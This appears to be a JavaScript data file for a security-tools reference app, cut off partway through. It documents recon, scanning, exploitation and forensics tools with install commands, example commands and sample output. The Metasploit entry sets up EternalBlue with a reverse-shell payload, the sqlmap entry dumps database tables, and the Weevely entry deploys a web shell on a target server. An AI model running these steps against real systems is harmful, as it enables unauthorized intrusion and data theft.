// ============================================
// CYBER TOOLS - Security Repository App
// All 20 Tools with Step-by-Step Guides
// ============================================

const toolsData = {
    recon: [
        { name: 'Subfinder', category: ' reconnaissance', description: 'Passive subdomain discovery using OSINT sources', website: 'https://github.com/projectdiscovery/subfinder', docs: true, exec: false },
        { name: 'Assetfinder', category: ' reconnaissance', description: 'Find domains and subdomains related to a given domain', website: 'https://github.com/tomnomnom/assetfinder', docs: true, exec: false },
        { name: 'Findomain', category: ' reconnaissance', description: 'The fastest and most complete subdomain enumerator', website: 'https://github.com/Findomain/Findomain', docs: true, exec: false },
        { name: 'Amass', category: ' reconnaissance', description: 'In-depth attack surface mapping and asset discovery', website: 'https://github.com/OWASP/Amass', docs: true, exec: false },
        { name: 'Sublist3r', category: ' reconnaissance', description: 'Fast subdomains enumeration tool for penetration testers', website: 'https://github.com/aboul3la/Sublist3r', docs: true, exec: false }
    ],
    scanning: [
        { name: 'Nmap', category: ' scanning', description: 'Network discovery and security auditing scanner', website: 'https://nmap.org/', docs: true, exec: true },
        { name: 'Masscan', category: ' scanning', description: 'Internet-scale port scanner capable of scanning the entire internet', website: 'https://github.com/robertdavidgraham/masscan', docs: true, exec: false },
        { name: 'Zmap', category: ' scanning', description: 'Fast network scanner designed for internet-scale network studies', website: 'https://zmap.io/', docs: true, exec: false },
        { name: 'Angry IP Scanner', category: ' scanning', description: 'Fast and friendly network scanner for Windows, Mac, and Linux', website: 'https://angryip.org/', docs: true, exec: false },
        { name: 'Unicornscan', category: ' scanning', description: 'Information gathering and correlation engine for security researchers', website: 'https://github.com/unicornscan/unicornscan', docs: true, exec: false }
    ],
    exploitation: [
        { name: 'Metasploit', category: ' exploitation', description: 'Penetration testing framework for developing and executing exploit code', website: 'https://www.metasploit.com/', docs: true, exec: true },
        { name: 'Sqlmap', category: ' exploitation', description: 'Automatic SQL injection and database takeover tool', website: 'http://sqlmap.org/', docs: true, exec: true },
        { name: 'Burp Suite', category: ' exploitation', description: 'Integrated platform for performing security testing of web applications', website: 'https://portswigger.net/burp', docs: true, exec: false },
        { name: 'Exploit-db', category: ' exploitation', description: 'The ultimate archive of exploits and vulnerable software', website: 'https://www.exploit-db.com/', docs: true, exec: false },
        { name: 'Weevely', category: ' exploitation', description: 'Weaponized web shell for stealthy post-exploitation', website: 'https://github.com/epinna/weevely3', docs: true, exec: false }
    ],
    forensics: [
        { name: 'Sleuth Kit', category: ' forensics', description: 'Library and collection of digital forensics tools', website: 'https://www.sleuthkit.org/', docs: true, exec: false },
        { name: 'Autopsy', category: ' forensics', description: 'Graphic interface to The Sleuth Kit and other digital forensics tools', website: 'https://www.autopsy.com/', docs: true, exec: false },
        { name: 'Volatility', category: ' forensics', description: 'Advanced memory forensics framework for incident response and malware analysis', website: 'https://www.volatilityfoundation.org/', docs: true, exec: false },
        { name: 'Strings', category: ' forensics', description: 'Extract printable character sequences from binary files', website: 'https://sourceware.org/binutils/docs/binutils/strings.html', docs: true, exec: true },
        { name: 'Wireshark', category: ' forensics', description: 'World\'s foremost network protocol analyzer for deep packet inspection', website: 'https://www.wireshark.org/', docs: true, exec: false }
    ]
};

// ============================================
// TOOL DOCUMENTATION - All 20 Tools
// ============================================

const toolDocs = {
    Subfinder: {
        title: 'SUBFINDER - Subdomain Discovery',
        category: 'RECONNAISSANCE',
        description: 'Passive subdomain discovery tool using OSINT sources. Finds subdomains of target domains using various public sources.',
        install: {
            linux: 'go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest\n\n# Or:\nsudo apt install subfinder',
            windows: 'Download from https://github.com/projectdiscovery/subfinder/releases\nExtract and run subfinder.exe',
            macos: 'brew install subfinder'
        },
        protocol: [
            { step: 'Install Subfinder', detail: 'Install using Go or package manager on your operating system.' },
            { step: 'Run Basic Scan', detail: 'Execute subfinder with the target domain to discover subdomains.' },
            { step: 'Save Results', detail: 'Use -o flag to save results to a file for further analysis.' },
            { step: 'Filter Output', detail: 'Filter results to remove duplicates and focus on live subdomains.' }
        ],
        commands: [
            { name: 'subfinder -d example.com', desc: 'Discover subdomains for example.com' },
            { name: 'subfinder -d example.com -o subs.txt', desc: 'Save results to subs.txt' },
            { name: 'subfinder -d example.com -silent', desc: 'Show only subdomains without banner' },
            { name: 'subfinder -d example.com -recursive', desc: 'Recursive subdomain enumeration' }
        ],
        output: `subfinder/v2.6.3
______________________________________________________________________________
   __      __     __   _   _   ____   __     __  _____   __  __  ___   ____  
   \ \    / /    |  \ | | | | |  _ \  \ \   / / | ____| |  \/  | |_ _| / ___|
    \ \  / /     |   \| | | | | |_) |  \ \ / /  |  _|   | |\/| |  | | \___ \
     \ \/ /      | |\  | | | | |  __/   \ V /   | |___  | |  | |  | |  ___) |
      \__/       |_| \_| |_| |_|_|       \_/    |_____| |_|  |_| |___| |____/ 
_____                                                                        

[INF] Current subdomain count for example.com: 15
[INF] Using passive sources only
example.com
www.example.com
mail.example.com
dev.example.com
api.example.com
blog.example.com`,
        useCases: [
            'Subdomain enumeration for reconnaissance',
            'Asset discovery for bug bounty programs',
            'Attack surface mapping',
            'DNS enumeration'
        ]
    },
    Assetfinder: {
        title: 'ASSETFINDER - Domain & Subdomain Discovery',
        category: 'RECONNAISSANCE',
        description: 'Find domains and subdomains related to a given domain using various passive sources.',
        install: {
            linux: 'go install github.com/tomnomnom/assetfinder@latest',
            windows: 'Download from https://github.com/tomnomnom/assetfinder/releases',
            macos: 'brew install assetfinder'
        },
        protocol: [
            { step: 'Install Assetfinder', detail: 'Install using Go package manager.' },
            { step: 'Run Discovery', detail: 'Execute assetfinder with the target domain.' },
            { step: 'Filter Subdomains', detail: 'Use --subs-only flag to show only subdomains.' },
            { step: 'Save Output', detail: 'Redirect output to a file for further processing.' }
        ],
        commands: [
            { name: 'assetfinder example.com', desc: 'Find domains and subdomains' },
            { name: 'assetfinder --subs-only example.com', desc: 'Show only subdomains' },
            { name: 'assetfinder example.com > results.txt', desc: 'Save results to file' }
        ],
        output: `example.com
www.example.com
mail.example.com
dev.example.com
api.example.com
shop.example.com
test.example.com`,
        useCases: [
            'Domain and subdomain discovery',
            'Reconnaissance for penetration testing',
            'Asset inventory',
            'OSINT gathering'
        ]
    },
    Findomain: {
        title: 'FINDOMINA - Fast Subdomain Enumerator',
        category: 'RECONNAISSANCE',
        description: 'The fastest and most complete subdomain enumerator using multiple public sources.',
        install: {
            linux: 'Download from https://github.com/Findomain/Findomain/releases\nchmod +x findomain-linux\n./findomain-linux',
            windows: 'Download findomain-windows.exe from releases',
            macos: 'Download findomain-osx from releases'
        },
        protocol: [
            { step: 'Download Binary', detail: 'Get the latest release from GitHub.' },
            { step: 'Run Enumeration', detail: 'Execute findomain with target domain.' },
            { step: 'View Results', detail: 'Review discovered subdomains.' },
            { step: 'Export Results', detail: 'Use -o flag to export to various formats.' }
        ],
        commands: [
            { name: 'findomain -t example.com', desc: 'Enumerate subdomains for target' },
            { name: 'findomain -t example.com -o', desc: 'Export results to file' },
            { name: 'findomain -t example.com --threads 50', desc: 'Run with 50 threads' }
        ],
        output: `[+] Starting findomain
[+] Target: example.com
[+] Using sources: crt.sh, hackertarget, bufferover, etc.
[+] Found 23 subdomains
www.example.com
mail.example.com
dev.example.com
api.example.com
staging.example.com`,
        useCases: [
            'Fast subdomain enumeration',
            'Reconnaissance for security testing',
            'Asset discovery',
            'Bug bounty hunting'
        ]
    },
    Amass: {
        title: 'AMASS - Attack Surface Mapping',
        category: 'RECONNAISSANCE',
        description: 'In-depth attack surface mapping and asset discovery tool using multiple techniques.',
        install: {
            linux: 'sudo apt install amass -y\n\n# Or from source:\ngo install -v github.com/owasp-amass/amass/v3/...@master',
            windows: 'Download from https://github.com/OWASP/Amass/releases',
            macos: 'brew install amass'
        },
        protocol: [
            { step: 'Define Target', detail: 'Specify the domain or organization for mapping.' },
            { step: 'Run Enumeration', detail: 'Execute amass enum to discover assets.' },
            { step: 'Review Assets', detail: 'Analyze subdomains, IPs, and ASNs.' },
            { step: 'Visualize', detail: 'Generate relationship graph with viz command.' },
            { step: 'Export', detail: 'Export results for further analysis.' }
        ],
        commands: [
            { name: 'amass enum -d example.com', desc: 'Enumerate subdomains' },
            { name: 'amass intel -org "Example Corp"', desc: 'Organization intelligence' },
            { name: 'amass viz -d3 -o graph.html', desc: 'Generate visualization graph' },
            { name: 'amass track -d example.com', desc: 'Monitor changes over time' }
        ],
        output: `[*] Enumerating subdomains for example.com
[*] Performing DNS resolution
[*] Performing reverse DNS
[*] Performing ASN enumeration

example.com
*.example.com       192.0.2.1
www.example.com     192.0.2.2
mail.example.com    192.0.2.3
dev.example.com     192.0.2.10`,
        useCases: [
            'Attack surface mapping',
            'Asset discovery',
            'Subdomain enumeration',
            'External network footprint analysis'
        ]
    },
    Sublist3r: {
        title: 'SUBLIST3R - Fast Subdomain Enumeration',
        category: 'RECONNAISSANCE',
        description: 'Fast subdomains enumeration tool for penetration testers using multiple search engines.',
        install: {
            linux: 'git clone https://github.com/aboul3la/Sublist3r.git\ncd Sublist3r\nsudo pip install -r requirements.txt\npython sublist3r.py -h',
            windows: 'Download from GitHub\nRun: python sublist3r.py -d example.com',
            macos: 'git clone https://github.com/aboul3la/Sublist3r.git\ncd Sublist3r\npip3 install -r requirements.txt'
        },
        protocol: [
            { step: 'Clone Repository', detail: 'Download Sublist3r from GitHub.' },
            { step: 'Install Dependencies', detail: 'Install required Python packages.' },
            { step: 'Run Enumeration', detail: 'Execute sublist3r.py with target domain.' },
            { step: 'Review Results', detail: 'Review discovered subdomains from search engines.' }
        ],
        commands: [
            { name: 'python sublist3r.py -d example.com', desc: 'Enumerate subdomains' },
            { name: 'python sublist3r.py -d example.com -o subs.txt', desc: 'Save results to file' },
            { name: 'python sublist3r.py -d example.com -v', desc: 'Verbose output' },
            { name: 'python sublist3r.py -d example.com -b', desc: 'Use Bing search engine' }
        ],
        output: `_____________________________________________________________
   ___                  ________      _
  /   \                |  ____\ \    / /
 / /\ \        _____   | |__   \ \  / /
 / ____ \      / _ \ \  |  __|   \ \/ /
/_/    \_\    |  __/ / | |____   \  /
           |_____/  |______|   \_/

Sublist3r - Fast Subdomains Enumeration
[-] Searching now: example.com..
[-] Google: 12 subdomains found
[-] Bing: 8 subdomains found
[-] Yahoo: 5 subdomains found
[-] Total Unique Subdomains: 18

www.example.com
mail.example.com
dev.example.com`,
        useCases: [
            'Fast subdomain enumeration',
            'Penetration testing reconnaissance',
            'Bug bounty hunting',
            'OSINT gathering'
        ]
    },
    Nmap: {
        title: 'NMAP - Network Mapper',
        category: 'SCANNING',
        description: 'Free and open-source utility for network discovery and security auditing.',
        install: {
            linux: 'sudo apt update\nsudo apt install nmap -y',
            windows: 'Download from https://nmap.org/download\nRun nmap-<version>-setup.exe',
            macos: 'brew install nmap'
        },
        protocol: [
            { step: 'Identify Target', detail: 'Determine the IP address or hostname to scan.' },
            { step: 'Choose Scan Type', detail: 'Select scan: SYN stealth, version detection, or full port scan.' },
            { step: 'Execute Scan', detail: 'Run nmap with your chosen flags against the target.' },
            { step: 'Analyze Results', detail: 'Review open ports, services, and versions.' },
            { step: 'Document Findings', detail: 'Record findings in a formal report.' }
        ],
        commands: [
            { name: 'nmap <target>', desc: 'Basic scan - checks 1000 most common ports' },
            { name: 'nmap -sS <target>', desc: 'TCP SYN stealth scan' },
            { name: 'nmap -sV <target>', desc: 'Service version detection' },
            { name: 'nmap -O <target>', desc: 'OS detection' },
            { name: 'nmap -p- <target>', desc: 'Full port scan (65535 ports)' },
            { name: 'nmap -A <target>', desc: 'Aggressive scan with OS and version detection' },
            { name: 'nmap -sn <network>', desc: 'Ping sweep - host discovery only' },
            { name: 'nmap --script vuln <target>', desc: 'Run vulnerability scanning scripts' }
        ],
        output: `Starting Nmap 7.93 at 2024-01-15 14:30:00 UTC
Nmap scan report for 192.168.1.10
Host is up (0.0024s latency).
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.2p1
80/tcp   open  http       Apache httpd 2.4.41
443/tcp  open  ssl/http   Apache httpd 2.4.41`,
        useCases: [
            'Network inventory and asset discovery',
            'Identifying open ports and running services',
            'OS fingerprinting for target profiling',
            'Firewall rule testing',
            'Vulnerability scanning with NSE scripts'
        ]
    },
    Masscan: {
        title: 'MASSCAN - Internet-Scale Port Scanner',
        category: 'SCANNING',
        description: 'Internet-scale port scanner capable of scanning the entire internet in under 6 minutes.',
        install: {
            linux: 'git clone https://github.com/robertdavidgraham/masscan.git\ncd masscan\nmake\nsudo make install',
            windows: 'Download from https://github.com/robertdavidgraham/masscan/releases',
            macos: 'brew install masscan'
        },
        protocol: [
            { step: 'Install Masscan', detail: 'Build from source or install via package manager.' },
            { step: 'Choose Targets', detail: 'Specify IP range or CIDR notation for scanning.' },
            { step: 'Select Ports', detail: 'Choose which ports to scan (--ports flag).' },
            { step: 'Set Rate', detail: 'Configure scan rate to avoid network congestion.' },
            { step: 'Run Scan', detail: 'Execute masscan and review results.' }
        ],
        commands: [
            { name: 'masscan 192.168.1.0/24 -p80', desc: 'Scan port 80 on entire subnet' },
            { name: 'masscan 10.0.0.0/8 -p0-65535 --rate 10000', desc: 'Full port scan at 10k packets/sec' },
            { name: 'masscan 192.168.1.1 -p22,80,443 -oX results.xml', desc: 'Scan specific ports, save XML' },
            { name: 'masscan --targets targets.txt -p- --rate 5000', desc: 'Scan targets from file' }
        ],
        output: `Starting masscan 1.3.2 at 2024-01-15 14:35:00 GMT
-- forced options: -sS -Pn --max-retries 1 --max-rtt-timeout 200ms --initial-rtt-timeout 150ms
-- max-rate 10000
Initiating SYN Stealth Scan
Scanning 1 hosts [65535 ports/host]
Discovered open port 80/tcp on 192.168.1.10
Discovered open port 443/tcp on 192.168.1.10
Discovered open port 22/tcp on 192.168.1.10`,
        useCases: [
            'Internet-scale port scanning',
            'Network discovery at scale',
            'Fast port enumeration',
            'Network security auditing'
        ]
    },
    Zmap: {
        title: 'ZMAP - Fast Network Scanner',
        category: 'SCANNING',
        description: 'Fast network scanner designed for internet-scale network studies.',
        install: {
            linux: 'sudo apt install zmap -y\n\n# Or from source:\ngit clone https://github.com/zmap/zmap.git\ncd zmap\n./configure && make && sudo make install',
            windows: 'Not officially supported on Windows\nUse WSL2 or Linux VM',
            macos: 'brew install zmap'
        },
        protocol: [
            { step: 'Install Zmap', detail: 'Install via package manager or build from source.' },
            { step: 'Select Target Network', detail: 'Specify CIDR notation for the target network.' },
            { step: 'Choose Port', detail: 'Select the port to scan (-p flag).' },
            { step: 'Configure Rate', detail: 'Set packets per second transmission rate.' },
            { step: 'Run Scan', detail: 'Execute zmap and collect results.' }
        ],
        commands: [
            { name: 'zmap -p 80 192.168.1.0/24', desc: 'Scan port 80 on subnet' },
            { name: 'zmap -p 443 10.0.0.0/8 --rate=10000', desc: 'Scan port 443 at high rate' },
            { name: 'zmap -p 22 -o results.csv 172.16.0.0/12', desc: 'Scan SSH port, save CSV' },
            { name: 'zmap -p 80 -o results.json 100.64.0.0/10', desc: 'Scan HTTP, save JSON' }
        ],
        output: `Sending probes to 16777216 hosts on port 80
Using blocklist file: /etc/zmap/blocklist
Probing at 10000 packets/second
Complete: 100.0% in 27 minutes
Hosts up: 12345
Open ports: 9876`,
        useCases: [
            'Internet-scale network studies',
            'Fast port discovery',
            'Network census',
            'Security research'
        ]
    },
    AngryIpScanner: {
        title: 'ANGRY IP SCANNER - Network Scanner',
        category: 'SCANNING',
        description: 'Fast and friendly network scanner for Windows, Mac, and Linux.',
        install: {
            linux: 'Download .deb or .rpm from https://angryip.org/download\nsudo dpkg -i angryip-scanner_*.deb',
            windows: 'Download installer from https://angryip.org/download\nRun the .exe installer',
            macos: 'Download .dmg from https://angryip.org/download\nDrag to Applications folder'
        },
        protocol: [
            { step: 'Install Scanner', detail: 'Download and install from official website.' },
            { step: 'Enter IP Range', detail: 'Specify the IP range to scan in the interface.' },
            { step: 'Start Scan', detail: 'Click Start button to begin scanning.' },
            { step: 'Review Results', detail: 'Review live hosts, open ports, and response times.' },
            { step: 'Export Results', detail: 'Export results to CSV, TXT, or XML format.' }
        ],
        commands: [
            { name: 'GUI: Enter IP range', desc: 'Use graphical interface to specify targets' },
            { name: 'GUI: Click Start', desc: 'Begin scanning the specified range' },
            { name: 'GUI: Export Results', desc: 'Save scan results to file' },
            { name: 'CLI: ipscan --help', desc: 'View command-line options' }
        ],
        output: `IP Address    Hostname    Ports    Status    Response Time
192.168.1.1   Router        80,443   Alive     2ms
192.168.1.10  Workstation   22,80    Alive     5ms
192.168.1.15  Server        22,445   Alive     3ms
192.168.1.20  Printer       631      Alive     8ms

4 hosts scanned, 4 alive`,
        useCases: [
            'Network discovery',
            'Host availability checking',
            'Port scanning',
            'Network troubleshooting'
        ]
    },
    Unicornscan: {
        title: 'UNICORNSCAN - Information Gathering Engine',
        category: 'SCANNING',
        description: 'Information gathering and correlation engine for security researchers.',
        install: {
            linux: 'sudo apt install unicornscan -y\n\n# Or from source:\ngit clone https://github.com/unicornscan/unicornscan.git\ncd unicornscan\n./configure && make && sudo make install',
            windows: 'Not officially supported\nUse WSL2 or Linux VM',
            macos: 'Not officially supported\nUse Docker or Linux VM'
        },
        protocol: [
            { step: 'Install Unicornscan', detail: 'Install via package manager or build from source.' },
            { step: 'Select Target', detail: 'Specify target IP or network range.' },
            { step: 'Choose Scan Type', detail: 'Select TCP, UDP, or ICMP scanning mode.' },
            { step: 'Configure Ports', detail: 'Specify ports to scan or use default range.' },
            { step: 'Execute Scan', detail: 'Run unicornscan and analyze results.' }
        ],
        commands: [
            { name: 'unicornscan -mT 192.168.1.10:a', desc: 'TCP scan all ports on target' },
            { name: 'unicornscan -mU 192.168.1.10:1-1000', desc: 'UDP scan ports 1-1000' },
            { name: 'unicornscan -mT 10.0.0.0/8:80', desc: 'TCP scan port 80 on network' },
            { name: 'unicornscan -mI 192.168.1.10', desc: 'ICMP ping scan' }
        ],
        output: `unicornscan 0.4.7: http://www.unicornscan.org

192.168.1.10:80	open	tcp	http	ttl 64
192.168.1.10:443	open	tcp	https	ttl 64
192.168.1.10:22	open	tcp	ssh	ttl 64
192.168.1.10:3389	closed	tcp	ms-wbt-server	ttl 64

Event: 3 hosts up scanned in 2.34 seconds`,
        useCases: [
            'Information gathering and correlation',
            'TCP/UDP/ICMP scanning',
            'Network reconnaissance',
            'Security research'
        ]
    },
    Metasploit: {
        title: 'METASPLOIT - Penetration Testing Framework',
        category: 'EXPLOITATION',
        description: 'Penetration testing framework for developing and executing exploit code against remote targets.',
        install: {
            linux: 'curl https://raw.githubusercontent.com/rapid7/metasploit-framework/master/msfupdate | bash',
            windows: 'Download installer from https://www.metasploit.com/download',
            macos: 'brew install metasploit'
        },
        protocol: [
            { step: 'Start Framework', detail: 'Launch msfconsole and wait for it to load.' },
            { step: 'Select Exploit', detail: 'Choose an exploit module matching the target vulnerability.' },
            { step: 'Configure Options', detail: 'Set RHOST, RPORT, LHOST, LPORT and other options.' },
            { step: 'Select Payload', detail: 'Choose a payload (reverse shell, meterpreter, etc.).' },
            { step: 'Execute Exploit', detail: 'Run the exploit to establish a session.' },
            { step: 'Post-Exploitation', detail: 'Run post-exploitation modules to gather information.' }
        ],
        commands: [
            { name: 'msfconsole', desc: 'Launch Metasploit Framework console' },
            { name: 'use exploit/windows/smb/ms17_010_eternalblue', desc: 'Select EternalBlue exploit module' },
            { name: 'set RHOST 192.168.1.10', desc: 'Set target IP address' },
            { name: 'set RPORT 445', desc: 'Set target port' },
            { name: 'set PAYLOAD windows/x64/meterpreter/reverse_tcp', desc: 'Set the payload' },
            { name: 'set LHOST 192.168.1.5', desc: 'Set your local IP for reverse connection' },
            { name: 'exploit', desc: 'Run the exploit against the target' },
            { name: 'sessions -l', desc: 'List active sessions' },
            { name: 'sessions -i 1', desc: 'Interact with session 1' }
        ],
        output: `msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOST 192.168.1.10
RHOST => 192.168.1.10
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST 192.168.1.5
LHOST => 192.168.1.5
msf6 exploit(windows/smb/ms17_010_eternalblue) > exploit

[*] Started reverse TCP handler on 192.168.1.5:4444
[*] 192.168.1.10:445 - Target OS: Windows 7 Professional 7601 Service Pack 1
[*] 192.168.1.10:445 - Exploit completed, but no session was created.`,
        useCases: [
            'Vulnerability exploitation and validation',
            'Penetration testing and red team exercises',
            'Post-exploitation and privilege escalation',
            'Security research and exploit development',
            'Incident response and compromise assessment'
        ]
    },
    Sqlmap: {
        title: 'SQLMAP - Automatic SQL Injection Tool',
        category: 'EXPLOITATION',
        description: 'Automates the process of detecting and exploiting SQL injection flaws and taking over of database servers.',
        install: {
            linux: 'git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev\ncd sqlmap-dev\npython3 sqlmap.py -h',
            windows: 'Download from https://sqlmap.org/\nExtract and run: python sqlmap.py -h',
            macos: 'brew install sqlmap'
        },
        protocol: [
            { step: 'Identify Target URL', detail: 'Find a URL with parameters that may be vulnerable to SQL injection.' },
            { step: 'Test for Vulnerability', detail: 'Run sqlmap against the target URL to detect SQL injection.' },
            { step: 'Enumerate Database', detail: 'If vulnerable, enumerate databases, tables, and columns.' },
            { step: 'Extract Data', detail: 'Use appropriate flags to extract specific data.' },
            { step: 'Report Findings', detail: 'Document all vulnerable parameters and extracted data.' }
        ],
        commands: [
            { name: 'sqlmap -u "<url>"', desc: 'Test URL for SQL injection vulnerabilities' },
            { name: 'sqlmap -u "<url>" --dbs', desc: 'Enumerate all databases' },
            { name: 'sqlmap -u "<url>" -D <db> --tables', desc: 'List tables in a specific database' },
            { name: 'sqlmap -u "<url>" -D <db> -T <table> --dump', desc: 'Dump all data from a table' },
            { name: 'sqlmap -u "<url>" --batch', desc: 'Run with default answers (non-interactive)' },
            { name: 'sqlmap -r request.txt', desc: 'Use HTTP request from file' },
            { name: 'sqlmap -u "<url>" --level=5 --risk=3', desc: 'Aggressive testing with high level and risk' }
        ],
        output: `sqlmap/1.6.2#dev@https://sqlmap.org/
[*] starting @ 14:32:10 /2024-01-15/

[14:32:10] [INFO] testing connection to the target URL
[14:32:11] [INFO] testing if the target URL is stable
[14:32:12] [INFO] testing if GET parameter 'id' is dynamic
[14:32:13] [INFO] confirming GET parameter 'id'
[14:32:14] [INFO] GET parameter 'id' is injectable
[14:32:15] [INFO] the back-end DBMS is MySQL
[14:32:16] [INFO] fetching database names
available databases [2]:
[*] information_schema
[*] users_db

[*] shutting down @ 14:32:20 /2024-01-15/`,
        useCases: [
            'Detect SQL injection vulnerabilities in web applications',
            'Enumerate database structure and contents',
            'Extract sensitive data from vulnerable databases',
            'Database security assessment and auditing',
            'Penetration testing for web application security'
        ]
    },
    BurpSuite: {
        title: 'BURP SUITE - Web Application Security Testing',
        category: 'EXPLOITATION',
        description: 'Integrated platform for performing security testing of web applications. Includes proxy, scanner, intruder, repeater, decoder, comparer, and sequencer tools.',
        install: {
            linux: 'Download from https://portswigger.net/burp/communitydownload\njava -jar burpsuite_community_linux_v2024_X_X.sh',
            windows: 'Download from https://portswigger.net/burp/communitydownload\nRun the Windows installer',
            macos: 'Download DMG from https://portswigger.net/burp/communitydownload\nInstall and drag to Applications'
        },
        protocol: [
            { step: 'Install Burp Suite', detail: 'Download Community or Professional edition from PortSwigger.' },
            { step: 'Configure Proxy', detail: 'Set up Burp as a proxy and configure your browser to traffic through it.' },
            { step: 'Install CA Certificate', detail: 'Install Burp\'s CA certificate in your browser for HTTPS interception.' },
            { step: 'Intercept Traffic', detail: 'Turn on intercept to view and modify HTTP requests/responses.' },
            { step: 'Map Application', detail: 'Use Spider to discover all endpoints and functionality.' },
            { step: 'Test for Vulnerabilities', detail: 'Use Scanner (Pro) or manual testing with Repeater/Intruder.' },
            { step: 'Generate Report', detail: 'Create a report of all findings for remediation.' }
        ],
        commands: [
            { name: 'burpsuite', desc: 'Launch Burp Suite application' },
            { name: 'Proxy > Intercept', desc: 'Enable HTTP request/response interception' },
            { name: 'Proxy > HTTP history', desc: 'View all intercepted traffic' },
            { name: 'Repeater', desc: 'Modify and resend individual requests' },
            { name: 'Intruder', desc: 'Automated attacks against specific parameters' },
            { name: 'Decoder', desc: 'Encode/decode data (URL, Base64, HTML, etc.)' },
            { name: 'Comparer', desc: 'Compare two pieces of data for differences' },
            { name: 'Sequencer', desc: 'Analyze randomness of session tokens' }
        ],
        output: `HTTP/1.1 200 OK
Date: Mon, 15 Jan 2024 14:45:30 GMT
Server: Apache/2.4.41 (Ubuntu)
Content-Type: text/html; charset=UTF-8
Content-Length: 1234

<!DOCTYPE html>
<html>
<head><title>Example Application</title></head>
<body>
<h1>Welcome to the Application</h1>
<form action="/login" method="POST">
<input type="text" name="username">
<input type="password" name="password">
<input type="submit" value="Login">
</form>
</body>
</html>`,
        useCases: [
            'Web application penetration testing',
            'Manual vulnerability testing and validation',
            'API security testing',
            'Session management analysis',
            'Input validation testing (XSS, SQL injection, etc.)'
        ]
    },
    ExploitDb: {
        title: 'EXPLOIT-DB - Exploit Archive',
        category: 'EXPLOITATION',
        description: 'The ultimate archive of exploits and vulnerable software maintained by Offensive Security.',
        install: {
            linux: 'Web-based: https://www.exploit-db.com/\n\n# Or searchsploit:\nsudo apt install exploitdb\nsearchsploit --update',
            windows: 'Web-based: https://www.exploit-db.com/\n\n# Or download searchsploit for Windows',
            macos: 'Web-based: https://www.exploit-db.com/\n\n# Or:\nbrew install exploitdb'
        },
        protocol: [
            { step: 'Visit Website', detail: 'Go to https://www.exploit-db.com/ to browse exploits.' },
            { step: 'Search Exploits', detail: 'Use search bar to find exploits by software, version, or CVE.' },
            { step: 'Review Details', detail: 'Read exploit description, affected versions, and proof of concept.' },
            { step: 'Download Code', detail: 'Download the exploit code or use searchsploit locally.' },
            { step: 'Test Safely', detail: 'Test exploits only in isolated lab environments.' }
        ],
        commands: [
            { name: 'searchsploit apache 2.4', desc: 'Search for Apache exploits' },
            { name: 'searchsploit --cve CVE-2021-44228', desc: 'Search by CVE number' },
            { name: 'searchsploit -w windows xp', desc: 'Show exploit URLs' },
            { name: 'searchsploit -m 43000', desc: 'Copy exploit to current directory' }
        ],
        output: `Exploit Title | Path
-------------------------------------------------------------
Apache HTTP Server 2.4.49 - Path Traversal | exploits/linux/remote/49993.py
Apache Log4j 2.x - Remote Code Execution | exploits/multiple/remote/50893.py
Microsoft Windows 7 - SMB Remote Code Execution | exploits/windows/remote/43000.py
WordPress 5.8.2 - Authenticated RCE | exploits/php/webapps/50999.py

Total: 15 results found`,
        useCases: [
            'Finding known exploits for vulnerabilities',
            'Penetration testing research',
            'Vulnerability validation',
            'Security education and training'
        ]
    },
    Weevely: {
        title: 'WEEVELY - Stealthy Web Shell',
        category: 'EXPLOITATION',
        description: 'Weaponized web shell for stealthy post-exploitation and remote access.',
        install: {
            linux: 'git clone https://github.com/epinna/weevely3\ncd weevely3\npip3 install -r requirements.txt',
            windows: 'Download from https://github.com/epinna/weevely3/releases\nRun with Python',
            macos: 'git clone https://github.com/epinna/weevely3\ncd weevely3\npip3 install -r requirements.txt'
        },
        protocol: [
            { step: 'Install Weevely', detail: 'Clone repository and install Python dependencies.' },
            { step: 'Generate Shell', detail: 'Create a weevely agent with a password.' },
            { step: 'Deploy Shell', detail: 'Upload the generated PHP file to the target web server.' },
            { step: 'Connect', detail: 'Connect to the deployed shell using weevely client.' },
            { step: 'Post-Exploitation', detail: 'Run commands, browse filesystem, and escalate privileges.' }
        ],
        commands: [
            { name: 'weevely generate password /tmp/agent.php', desc: 'Generate weevely agent with password' },
            { name: 'weevely http://target.com/agent.php password', desc: 'Connect to deployed weevely shell' },
            { name: 'weevely http://target.com/agent.php password shell', desc: 'Connect and get interactive shell' },
            { name: 'weevely http://target.com/agent.php password audit', desc: 'Run security audit module' }
        ],
        output: `[+] weevely 3.3.0
[+] Target: http://target.com/agent.php
[+] Password: ********
[+] Session opened

weevely> whoami
www-data
weevely> pwd
/var/www/html
weevely> ls
index.php
agent.php
uploads/
config.php`,
        useCases: [
            'Post-exploitation remote access',
            'Web shell deployment and management',
            'Command execution on compromised servers',
            'Privilege escalation and lateral movement'
        ]
    },
    SleuthKit: {
        title: 'SLEUTH KIT - Digital Forensics Library',
        category: 'FORENSICS',
        description: 'Library and collection of digital forensics tools for disk analysis and forensic investigation.',
        install: {
            linux: 'sudo apt install sleuthkit',
            windows: 'Download from https://www.sleuthkit.org/download.php',
            macos: 'brew install sleuthkit'
        },
        protocol: [
            { step: 'Install Sleuth Kit', detail: 'Install via package manager or from source.' },
            { step: 'Identify Disk Image', detail: 'Locate the disk image or device to analyze.' },
            { step: 'Identify File System', detail: 'Use fsstat to identify the file system type.' },
            { step: 'List Files', detail: 'Use fls to list files and directories.' },
            { step: 'Recover Files', detail: 'Use icat or icat to recover deleted files.' },
            { step: 'Create Timeline', detail: 'Use mactime to create a file system timeline.' }
        ],
        commands: [
            { name: 'fsstat image.dd', desc: 'Display file system details' },
            { name: 'fls -r image.dd', desc: 'List files recursively' },
            { name: 'icat image.dd 123 > recovered.txt', desc: 'Recover file by inode number' },
            { name: 'mactime -b body.file > timeline.txt', desc: 'Create timeline report' },
            { name: 'ils image.dd', desc: 'List inode details' },
            { name: 'ffs -a image.dd', desc: 'Display file system metadata' }
        ],
        output: `FILE SYSTEM INFORMATION
---------------------------------------------
File System Type: NTFS
Volume Serial Number: 1234ABCD
OEM Name: NTFS
Volume Size: 500 GB

META DATA INFORMATION
---------------------------------------------
Inode: 123
Allocated: Yes
File Name: document.pdf
Size: 45234 bytes
Modified: 2024-01-15 14:30:00
Accessed: 2024-01-15 14:35:00
Changed: 2024-01-15 14:30:00`,
        useCases: [
